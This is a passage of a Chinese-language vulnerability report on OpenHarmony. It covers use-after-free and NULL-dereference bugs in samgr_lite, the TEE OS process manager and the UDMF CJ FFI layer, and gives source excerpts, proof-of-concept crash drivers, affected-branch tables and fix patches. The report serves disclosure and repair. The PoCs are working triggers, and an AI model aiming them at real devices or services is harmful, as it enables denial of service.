**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

把 HILOG_ERROR 移到 SAMGR_Free 之前（先记录再释放）；见 cases/samgr_lite_syscap_uaf/patch.diff（镜像 patches/samgr_lite_syscap_uaf.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/systemabilitymgr/samgr_lite/samgr_server/source/samgr_server.c
+++ b/foundation/systemabilitymgr/samgr_lite/samgr_server/source/samgr_server.c
@@ -635,8 +635,8 @@
         }
         impl->isRegister = cJSON_IsTrue(isRegister);
         if (VECTOR_Add(&(g_server.sysCapabilitys), impl) == INVALID_INDEX) {
-            SAMGR_Free(impl);
             HILOG_ERROR(HILOG_MODULE_SAMGR, "system capability %s register failed!", impl->name);
+            SAMGR_Free(impl);
             continue;
         }
         sysCapNum++;

```

---

## tee-os-kernel-procmgr-unlock-after-free

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/tee/tee_os_kernel |
| 源码文件 | user/system-services/system-servers/procmgr/procmgr.c:180-244（handle_wait） |
| 关键行号 | [213, 235] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-416 |

> 源码片段（`user/system-services/system-servers/procmgr/procmgr.c:180-244（handle_wait）` 关键行号 [213, 235]，摘自案例目录 `source_snippet.txt`）：

```c

    ipc_return(ipc_msg, 0);
}

static void handle_wait(ipc_msg_t *ipc_msg, badge_t client_badge,
                        struct proc_request *pr)
{
    struct proc_node *client_proc;
    struct proc_node *child;
    struct proc_node *proc;
    pid_t ret_pid;

    /* Get client_proc */
    client_proc = get_proc_node(client_badge);
    assert(client_proc);

    while (1) {
        /* Use a lock to synsynchronize this function and del_proc_node */
        pthread_mutex_lock(&client_proc->lock);
        child = NULL;
        for_each_in_list (
            proc, struct proc_node, node, &client_proc->children) {
            if (proc->pid == pr->wait.pid || pr->wait.pid == -1) {
                child = proc;
                break;
            }
        }

        if (!child || (child->pid != pr->wait.pid && pr->wait.pid != -1)) {
            /* wrong pid */
            pthread_mutex_unlock(&client_proc->lock);
            ipc_return(ipc_msg, -ESRCH);
        }

        /* Found. */
        debug("Found process with pid=%d proc=%p\n", pr->wait.pid, child);

        pthread_mutex_lock(&child->wait_lock);
        if (READ_ONCE(child->state) == PROC_STATE_EXIT) {
            /*
             * The exit status has been set but the node
             * has not been removed from its parent process`s
             * child list.
             */
            debug("Process (pid=%d, proc=%p) exits with %d\n",
                  pr->wait.pid,
                  child,
                  child->exitstatus);
            pr->wait.exitstatus = child->exitstatus;
            ret_pid = child->pid;
            /*
             * Delete the child node from the children list of
             * parent. and recycle the proc node of child.
             */
            pthread_mutex_lock(&recycle_lock);
            list_del(&child->node);
            free_proc_node_resource(child);
            free(child);
            pthread_mutex_unlock(&recycle_lock);
            pthread_mutex_unlock(&child->wait_lock);
            pthread_mutex_unlock(&client_proc->lock);
            ipc_return(ipc_msg, ret_pid);
        } else {
            pthread_mutex_unlock(&client_proc->lock);
            pthread_cond_wait(&child->wait_cv, &child->wait_lock);
            pthread_mutex_unlock(&child->wait_lock);
        }
    }
}

static void handle_get_thread_cap(ipc_msg_t *ipc_msg, badge_t client_badge,
                                  struct proc_request *pr)
{

```

### 2. 漏洞详细描述

handle_wait 在 child->state == PROC_STATE_EXIT 分支里 L233 free(child) 把内嵌 wait_lock 的整个 proc_node 释放，L235 紧接着 pthread_mutex_unlock(&child->wait_lock)——解锁对象就在刚释放的块内（harness 布局下 240 字节块内偏移 40）。L213 的加锁与 L235 的解锁是同一个表达式 &child->wait_lock，中间插入 free；同函数 else 分支（L238-241）只在未释放时解锁，可证顺序写反。

**触发条件**：任意 TEE 进程对已经退出的子进程调用 wait()/waitpid()：procmgr 的 handle_wait 里 child->state == PROC_STATE_EXIT 为真（这是 wait 的常规返回条件），执行 free(child) 后再 pthread_mutex_unlock(&child->wait_lock)。无需错误注入或竞态。

**影响路径**：TEE 内进程 wait()/waitpid() → IPC PROC_REQ_WAIT → procmgr.c:343-344 case PROC_REQ_WAIT → handle_wait（L180）

### 3. PoC 源代码

```c
/* Reproduction driver for TEE OS procmgr handle_wait unlock-after-free (CWE-416).
 *
 * Case: tee_os_kernel_procmgr_unlock_after_free
 * Defect: base/tee/tee_os_kernel/user/system-services/system-servers/procmgr/procmgr.c
 *   L213 pthread_mutex_lock(&child->wait_lock);
 *   L233 free(child);                                  // whole proc_node freed
 *   L235 pthread_mutex_unlock(&child->wait_lock);      // unlock on freed memory
 *
 * This is the same driver as tools/harness/repro/tee_procmgr_wait/harness.c:
 * it includes handle_wait() verbatim (extracted.inc = procmgr.c L180-244) and
 * the TEE OS list/proc_node definitions (shim.h). get_proc_node,
 * free_proc_node_resource, debug and ipc_return are doubles; the mutex unlock
 * is routed through a probe because ASan does not instrument libc internals.
 *
 *   bash tools/harness/repro/tee_procmgr_wait/build.sh            trigger
 *   bash tools/harness/repro/tee_procmgr_wait/build.sh control    pid not found
 */
/* Equivalent ASan harness for TEE OS procmgr handle_wait UAF (write/read on freed
 * proc_node through its embedded wait_lock).
 *
 * Case: tee_os_kernel_procmgr_unlock_after_free
 * Defect: user/system-services/system-servers/procmgr/procmgr.c:180-244
 *   handle_wait():
 *     L213 pthread_mutex_lock(&child->wait_lock);
 *     ...
 *     L233 free(child);                                    // whole node freed
 *     L235 pthread_mutex_unlock(&child->wait_lock);               // unlock on freed memory
 *
 * This driver includes handle_wait() verbatim (extracted.inc, lines 180-244) and
 * links the same list/proc_node definitions from the TEE OS tree (see shim.h).
 * The only doubles are: get_proc_node (returns our client node), free_proc_node_
 * resource (no-op; in the real code it runs BEFORE free(child)), debug, ipc_return.
 * pthread_mutex_unlock is routed through a probe that performs one instrumented
 * read of the mutex word before calling the real unlock, because ASan does not
 * instrument libc internals (tested separately: free + real unlock yields no
 * ASan report).
 *
 *   ./build.sh            trigger: child state == PROC_STATE_EXIT, wait(pid=42)
 *                         -> free(child) then unlock(&child->wait_lock) -> UAF
 *   ./build.sh control    pid not in children -> ipc_return(-ESRCH), exit 0
 */
#include "shim.h"

pthread_mutex_t recycle_lock = PTHREAD_MUTEX_INITIALIZER;
struct proc_node *g_client_proc;
long g_ipc_return_ret;
int g_ipc_return_called;

#include "extracted.inc"

static struct proc_node *make_node(pid_t pid)
{
    struct proc_node *n = (struct proc_node *)calloc(1, sizeof(*n));
    if (n == NULL) {
        abort();
    }
    n->pid = pid;
    pthread_mutex_init(&n->wait_lock, NULL);
    pthread_cond_init(&n->wait_cv, NULL);
    pthread_mutex_init(&n->lock, NULL);
    init_list_head(&n->children);
    init_list_head(&n->node);
    return n;
}

int main(int argc, char **argv)
{
    int control = (argc > 1 && strcmp(argv[1], "control") == 0);

    struct proc_node *client = make_node(100);
    struct proc_node *child = make_node(42);
    child->state = PROC_STATE_EXIT;
    child->exitstatus = 9;
    list_add(&child->node, &client->children);
    g_client_proc = client;

    struct proc_request pr;
    memset(&pr, 0, sizeof(pr));
    pr.req = 2;                    /* PROC_REQ_WAIT */
    pr.wait.pid = control ? 4242 : 42;

    printf("[run] handle_wait(pid=%d, child=%p, child->state=%d, child->exitstatus=%d)\n",
           pr.wait.pid, (void *)child, (int)child->state, child->exitstatus);
    fflush(stdout);

    handle_wait(NULL, 1 /*badge*/, &pr);

    printf("[run] handle_wait returned unexpectedly; exitstatus=%d\n", pr.wait.exitstatus);
    return 1;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/tee_procmgr_wait/build.sh          # trigger -> ASan heap-use-after-free', 'bash tools/harness/repro/tee_procmgr_wait/build.sh control  # pid not found -> ipc_return(-3), exit 0']

### 4. 影响分析

**影响的代码模块**：base/tee/tee_os_kernel

**影响的功能模块**：base/tee/tee_os_kernel · user/system-services/system-servers/procmgr

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 f4ef1dbe90ad 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 3 = 运行实证 1 + 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

把 free(child) 移到 pthread_mutex_unlock(&child->wait_lock) 之后（补丁放在 unlock(&client_proc->lock) 之前）；保持 recycle_lock 先于 wait_lock 的释放顺序。见 cases/tee_os_kernel_procmgr_unlock_after_free/patch.diff（镜像 patches/tee_os_kernel_procmgr_unlock_after_free.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/base/tee/tee_os_kernel/user/system-services/system-servers/procmgr/procmgr.c
+++ b/base/tee/tee_os_kernel/user/system-services/system-servers/procmgr/procmgr.c
@@ -230,9 +230,9 @@
             pthread_mutex_lock(&recycle_lock);
             list_del(&child->node);
             free_proc_node_resource(child);
-            free(child);
             pthread_mutex_unlock(&recycle_lock);
             pthread_mutex_unlock(&child->wait_lock);
+            free(child);
             pthread_mutex_unlock(&client_proc->lock);
             ipc_return(ipc_msg, ret_pid);
         } else {

```

---

## udmf-cj-free-null

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf |
| 源码文件 | foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp:139-152（FfiUDMFFreeDataProperties：L141 解引用 properties） |
| 关键行号 | [139, 157] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp:139-152（FfiUDMFFreeDataProperties：L141 解引用 properties）` 关键行号 [139, 157]，摘自案例目录 `source_snippet.txt`）：

```c
    prop->shareOptions = UDMF::ShareOptions(properties.shareOptions);
    data->unifiedData_->SetProperties(prop);
}

FFI_EXPORT void FfiUDMFFreeDataProperties(CUnifiedDataProperties *properties)
{
    CParameters *p = properties->extras.head;
    for (int64_t i = 0; i < properties->extras.size; i++) {
        free(p[i].key);
        free(p[i].value);
        p[i].key = nullptr;
        p[i].value = nullptr;
    }
    free(p);
    free(properties->tag);
    p = nullptr;
    properties->tag = nullptr;
}

FFI_EXPORT void FfiUDMFFreeCArrString(CArrString *arrStr)
{
    Utils::FreeCArrString(*arrStr);

```

### 2. 漏洞详细描述

四个 FFI_EXPORT 释放辅助函数没有 NULL 检查：FfiUDMFFreeDataProperties 首行 `CParameters *p = properties->extras.head;`（unified_data_ffi.cpp:141）；FfiUDMFFreeCArrString 直接 `Utils::FreeCArrString(*arrStr)`（L156；utils.cpp:47-58 访问 arrStr.head）；FfiUDMFFreeCjValueType 首行 `if (val->string != nullptr)`（unified_record_ffi.cpp:290）；FfiUDMFFreeCRecord 首行 `Utils::FreeCArrString(record->keys)`（L303）。而同一面板的 FfiUDMFFreeStringData 调 free（free(NULL) 合法）与 FfiUDMFFreeArrI64Data `if (ptr == nullptr || ptr->head == nullptr) return;` 均安全接受 NULL，属释放函数族漏检。调用方在可选/空对象清理路径传入 NULL 即在 FFI 导出边界写/读地址 0 崩溃。

**触发条件**：分别调用 FfiUDMFFreeDataProperties(NULL)、FfiUDMFFreeCArrString(NULL)、FfiUDMFFreeCRecord(NULL)、FfiUDMFFreeCjValueType(NULL)（各模式独立进程）。对照：FfiUDMFFreeStringData(NULL) 与 FfiUDMFFreeArrI64Data(NULL) 正常返回，control_exit=0。

**影响路径**：FfiUDMFFreeDataProperties（unified_data_ffi.cpp:139-152）；同族 FfiUDMFFreeCArrString（L154-157）、FfiUDMFFreeCjValueType（unified_record_ffi.cpp:288-299）、FfiUDMFFreeCRecord（L301-309）

### 3. PoC 源代码

```c
/* Real-library client for UDMF CJ FFI free helpers dereferencing NULL.
 *
 * Target: real libcj_unified_data_channel_ffi.z.so
 *   void FfiUDMFFreeDataProperties(CUnifiedDataProperties *properties);
 *   void FfiUDMFFreeCArrString(CArrString *arrStr);
 *   void FfiUDMFFreeCRecord(CRecord *record);
 *   void FfiUDMFFreeCjValueType(CJValueType *val);
 *
 * Four exported free helpers dereference their pointer argument without a
 * null check, while sibling helpers FfiUDMFFreeStringData (free(NULL)) and
 * FfiUDMFFreeArrI64Data (explicit null check) safely accept NULL.
 *
 *   ./client <lib> control          -> free(NULL) siblings return normally
 *   ./client <lib> trigger_props    -> FfiUDMFFreeDataProperties(NULL)
 *   ./client <lib> trigger_arrstr   -> FfiUDMFFreeCArrString(NULL)
 *   ./client <lib> trigger_record   -> FfiUDMFFreeCRecord(NULL)
 *   ./client <lib> trigger_valtype  -> FfiUDMFFreeCjValueType(NULL)
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

using FreePropsFn = void (*)(void *);
using FreeArrStrFn = void (*)(void *);
using FreeRecordFn = void (*)(void *);
using FreeValTypeFn = void (*)(void *);
using FreeStrFn = void (*)(char *);
using FreeArrI64Fn = void (*)(void *);

int main(int argc, char **argv)
{
    setvbuf(stdout, nullptr, _IONBF, 0);
    setvbuf(stderr, nullptr, _IONBF, 0);
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger_props|trigger_arrstr|trigger_record|trigger_valtype>\n", argv[0]);
        return 2;
    }
    const char *mode = argv[2];
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto freeProps = reinterpret_cast<FreePropsFn>(dlsym(h, "FfiUDMFFreeDataProperties"));
    auto freeArrStr = reinterpret_cast<FreeArrStrFn>(dlsym(h, "FfiUDMFFreeCArrString"));
    auto freeRecord = reinterpret_cast<FreeRecordFn>(dlsym(h, "FfiUDMFFreeCRecord"));
    auto freeValType = reinterpret_cast<FreeValTypeFn>(dlsym(h, "FfiUDMFFreeCjValueType"));
    auto freeStr = reinterpret_cast<FreeStrFn>(dlsym(h, "FfiUDMFFreeStringData"));
    auto freeArrI64 = reinterpret_cast<FreeArrI64Fn>(dlsym(h, "FfiUDMFFreeArrI64Data"));
    if (freeProps == nullptr || freeArrStr == nullptr || freeRecord == nullptr || freeValType == nullptr ||
        freeStr == nullptr || freeArrI64 == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    if (strcmp(mode, "control") == 0) {
        fprintf(stderr, "[run] control FfiUDMFFreeStringData(NULL)\n");
        freeStr(nullptr);
        fprintf(stderr, "[run] control FfiUDMFFreeArrI64Data(NULL)\n");
        freeArrI64(nullptr);
        fprintf(stderr, "[run] control siblings returned\n");
        return 0;
    }

    if (strcmp(mode, "trigger_props") == 0) {
        fprintf(stderr, "[run] trigger FfiUDMFFreeDataProperties(NULL)\n");
        freeProps(nullptr);
    } else if (strcmp(mode, "trigger_arrstr") == 0) {
        fprintf(stderr, "[run] trigger FfiUDMFFreeCArrString(NULL)\n");
        freeArrStr(nullptr);
    } else if (strcmp(mode, "trigger_record") == 0) {
        fprintf(stderr, "[run] trigger FfiUDMFFreeCRecord(NULL)\n");
        freeRecord(nullptr);
    } else if (strcmp(mode, "trigger_valtype") == 0) {
        fprintf(stderr, "[run] trigger FfiUDMFFreeCjValueType(NULL)\n");
        freeValType(nullptr);
    } else {
        fprintf(stderr, "[run] unknown mode %s\n", mode);
        return 2;
    }
    fprintf(stderr, "[run] returned unexpectedly\n");
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/udmf_cj_free_null/run.sh      # control exit 0; 四个 trigger 均 SIGSEGV exit 139', 'bash tools/harness/repro/udmf_cj_free_null/run_gdb.sh trigger_props  # gdb：libcj_unified_data_channel_ffi 0x173eb = unified_data_ffi.cpp:141']

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/udmf

**影响的功能模块**：foundation/distributeddatamgr/udmf · interfaces/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 2 = 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在四个释放函数首行增加 NULL 检查并直接返回（与 FfiUDMFFreeArrI64Data 及上游 master 770f3433 修复一致）：`if (properties/arrStr/val/record == nullptr) { return; }`。补丁见 cases/udmf_cj_free_null/patch.diff（镜像 patches/udmf_cj_free_null.patch，覆盖 2 文件 4 函数）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp
@@ -138,6 +138,9 @@
 
 FFI_EXPORT void FfiUDMFFreeDataProperties(CUnifiedDataProperties *properties)
 {
+    if (properties == nullptr) {
+        return;
+    }
     CParameters *p = properties->extras.head;
     for (int64_t i = 0; i < properties->extras.size; i++) {
         free(p[i].key);
@@ -153,6 +156,9 @@
 
 FFI_EXPORT void FfiUDMFFreeCArrString(CArrString *arrStr)
 {
+    if (arrStr == nullptr) {
+        return;
+    }
     Utils::FreeCArrString(*arrStr);
 }
 }
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp
@@ -287,6 +287,9 @@
 
 FFI_EXPORT void FfiUDMFFreeCjValueType(CJValueType *val)
 {
+    if (val == nullptr) {
+        return;
+    }
     if (val->string != nullptr) {
         free(val->string);
         val->string = nullptr;
@@ -300,6 +303,9 @@
 
 FFI_EXPORT void FfiUDMFFreeCRecord(CRecord *record)
 {
+    if (record == nullptr) {
+        return;
+    }
     Utils::FreeCArrString(record->keys);
     Utils::FreeCArrString(record->values);
     record->keys.head = nullptr;

```

---

## udmf-ffi-setproperties-null-tag

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf |
| 源码文件 | foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp:134（FfiUDMFSetProperties 对 properties.tag 未判空直传 Utils::MallocCString） |
| 关键行号 | [134] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp:134（FfiUDMFSetProperties 对 properties.tag 未判空直传 Utils::MallocCString）` 关键行号 [134]，摘自案例目录 `source_snippet.txt`）：

```c
    auto prop = data->unifiedData_->GetProperties();
    AAFwk::WantParams wantP;
    SetDataParameters(properties.extras, wantP);
    prop->extras = wantP;
    prop->tag = Utils::MallocCString(properties.tag);
    prop->shareOptions = UDMF::ShareOptions(properties.shareOptions);
    data->unifiedData_->SetProperties(prop);
}

```

### 2. 漏洞详细描述

FfiUDMFSetProperties 对 properties.tag 未判空即传入 Utils::MallocCString（形参 const std::string&，utils.cpp:18）——char* NULL 隐式构造 std::string(nullptr) → strlen(NULL) SIGSEGV。round-trip 自毁论据：FfiUDMFGetProperties 对空存储 tag 本来就返回 nullptr（MallocCString 对空 std::string 返回 nullptr），即 getter 的合法输出直接喂回 setter 必崩——可达性不依赖恶意调用者，正常 API 使用模式即触发。

**触发条件**：调用 FfiUDMFSetProperties 传入 CUnifiedDataProperties.tag=NULL（extras/timestamp 等其他字段正常），Utils::MallocCString 的 const std::string& 形参由空 char* 构造 std::string 并在 strlen(NULL) 崩溃；head=NULL/size=0 及旧候选对照不崩。

**影响路径**：FfiUDMFSetProperties（FFI 导出符号；CUnifiedDataProperties.tag 直传 Utils::MallocCString）

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ UDMF exported ABI.
 * ABI source: udmf interfaces/cj/include/unified_data_impl.h
 *   CParameters { int8_t valueType; char* key; void* value; int64_t size; }
 *   CArrParameters { CParameters* head; int64_t size; }
 *   CUnifiedDataProperties { CArrParameters extras; char* tag; int64_t timestamp; int32_t shareOptions; }
 * Type codes (interfaces/cj/src/unified_data_parameter_parse.cpp:34-39):
 *   I32_TYPE=0 I64_TYPE=1 DOUBLE_TYPE=2 BOOL_TYPE=3 STR_TYPE=4 UINT8_ARRAY_TYPE=5
 *
 * Candidate A (stale, expected falsified on this snapshot):
 *   SetDataParameters enters head+i loop — current code guards head==nullptr
 *   (unified_data_parameter_parse.cpp SetDataParameters first if-statement).
 * Candidate B (under test, expected crash):
 *   FfiUDMFSetProperties -> prop->tag = Utils::MallocCString(properties.tag)
 *   (interfaces/cj/src/unified_data_ffi.cpp FfiUDMFSetProperties body);
 *   MallocCString takes const std::string& (interfaces/cj/src/utils.cpp:18),
 *   so tag==NULL constructs std::string(nullptr) -> strlen(NULL) SIGSEGV.
 *   Note FfiUDMFGetProperties returns tag=nullptr for an empty stored tag,
 *   i.e. the getter's own output is not valid setter input (round-trip crash).
 * Prerequisite: FfiUDMFUnifiedDataConstructor() must return a valid id.
 * No target implementation is copied into this client.
 *
 * Case matrix (sequential single process; the crash case is placed last so
 * earlier cases' done-markers give crash attribution):
 *   0  extras{valid 1 param I32, size=1} + tag="rt-tag"   control
 *   1  extras{head=NULL, size=3}          + tag="rt-tag"  stale candidate
 *   2  extras{head=NULL, size=0}          + tag="rt-tag"  zero-size control
 *   3  extras{valid 1 param I32, size=1}  + tag=NULL      candidate B
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct { int8_t valueType; char *key; void *value; int64_t size; } CParameters;
typedef struct { CParameters *head; int64_t size; } CArrParameters;
typedef struct {
    CArrParameters extras;
    char *tag;
    int64_t timestamp;
    int32_t shareOptions;
} CUnifiedDataProperties;

_Static_assert(sizeof(void *) == 8, "x86_64 caller required");

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }

    int64_t (*constructor)(void) =
        (int64_t (*)(void))dlsym(library, "FfiUDMFUnifiedDataConstructor");
    void (*set_props)(int64_t, CUnifiedDataProperties) =
        (void (*)(int64_t, CUnifiedDataProperties))dlsym(library, "FfiUDMFSetProperties");
    if (!constructor || !set_props) { fputs("missing UDMF export\n", stderr); return 4; }

    puts("stage=env_probe start");
    int64_t data_id = constructor();
    printf("stage=env_probe constructor id=%lld\n", (long long)data_id);
    if (data_id <= 0) { puts("stage=env_probe failed"); return 10; }
    puts("stage=env_probe ok");

    CParameters valid_param = { 0 /*I32_TYPE*/, "k0", NULL, 0 };
    int32_t valid_val = 42;
    valid_param.value = &valid_val;

    const struct {
        CUnifiedDataProperties props;
        const char *name;
    } cases[] = {
        { { { &valid_param, 1 },  "rt-tag", 0, 1 }, "valid_control" },
        { { { NULL, 3 },           "rt-tag", 0, 1 }, "null_head_size3_stale_candidate" },
        { { { NULL, 0 },           "rt-tag", 0, 1 }, "null_head_size0_control" },
        { { { &valid_param, 1 },  NULL,     0, 1 }, "null_tag_candidate" },
    };

    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start head=%p tag=%s size=%lld\n", k, cases[k].name,
               (void *)cases[k].props.extras.head,
               cases[k].props.tag ? cases[k].props.tag : "(null)",
               (long long)cases[k].props.extras.size);
        set_props(data_id, cases[k].props);
        printf("case=%zu name=%s done\n", k, cases[k].name);
    }
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
真库运行级：libcj_unified_data_channel_ffi.z.so（官方完整树构建，317/317 全绿，sha256 773867c9...213ee59）dlopen 驱动 tools/validation_cases/udmf_null_tag.c：case0-2 对照/证伪 不崩（含旧候选 extras.head=NULL 证伪）；case3（tag=NULL）→ SIGSEGV（run.exit=139）；gdb add-symbol-file 符号化 #0 strlen → #3 FfiUDMFSetProperties（unified_data_ffi.cpp:134）。evidence zip sha256 a70accc9...14df（run1+run2+MANIFEST）。

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/udmf

**影响的功能模块**：foundation/distributeddatamgr/udmf · interfaces/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 2 = 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

FfiUDMFSetProperties 对 properties.tag 判空（tag != nullptr ? Utils::MallocCString(...) : 空串语义），或 Utils::MallocCString 增加 const char* 判空重载（与 UDMF_REAL_LIBRARY_CONFIRM_20261009.md 后续节一致）；同步核查同文件其余直传点。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（udmf_ffi_setproperties_null_tag）
# 口径：FfiUDMFSetProperties 对 properties.tag 判空；或为 Utils::MallocCString增加 const char* 判空重载（工单给了两个可选口径，本补丁取入口判空）。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp
@@ -131,7 +131,9 @@
     AAFwk::WantParams wantP;
     SetDataParameters(properties.extras, wantP);
     prop->extras = wantP;
-    prop->tag = Utils::MallocCString(properties.tag);
+    // tag 为 CJ 侧可空字符串：空指针按空串语义，防 std::string(nullptr) 崩溃
+    // （round-trip 论据：GetProperties 对空 tag 本就返回 nullptr）
+    prop->tag = properties.tag != nullptr ? Utils::MallocCString(properties.tag) : "";
     prop->shareOptions = UDMF::ShareOptions(properties.shareOptions);
     data->unifiedData_->SetProperties(prop);
 }

```

---

## udmf-record-details-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf |
| 源码文件 | foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp:109-128（FfiUDMFFileSetDetails：L111 size 校验、L121-125 head[i] 循环未判空） |
| 关键行号 | [109, 202] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_record_ffi.cpp:109-128（FfiUDMFFileSetDetails：L111 size 校验、L121-125 head[i] 循环未判空）` 关键行号 [109, 202]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return instance->GetFileDetails();
}

int64_t FfiUDMFFileSetDetails(int64_t id, CRecord record)
{
    if (record.keys.size != record.values.size) {
        LOGE("Param error. The number of key and value mismatch.");
        return ERR_INIT_FAILED;
    }
    auto instance = FFIData::GetData<CUnifiedRecord>(id);
    if (instance == nullptr) {
        LOGE("Get unifiedRecord failed. Instance is null.");
        return ERR_INIT_FAILED;
    }
    std::map<std::string, std::string> details;
    for (int64_t i = 0; i < record.keys.size; i++) {
        std::string key{record.keys.head[i]};
        std::string value{record.values.head[i]};
        details[key] = value;
    }
    instance->SetFileDetails(details);
    return NO_ERROR;
}

char *FfiUDMFImageGetImageUri(int64_t id)
{
    auto instance = FFIData::GetData<CUnifiedRecord>(id);

```

### 2. 漏洞详细描述

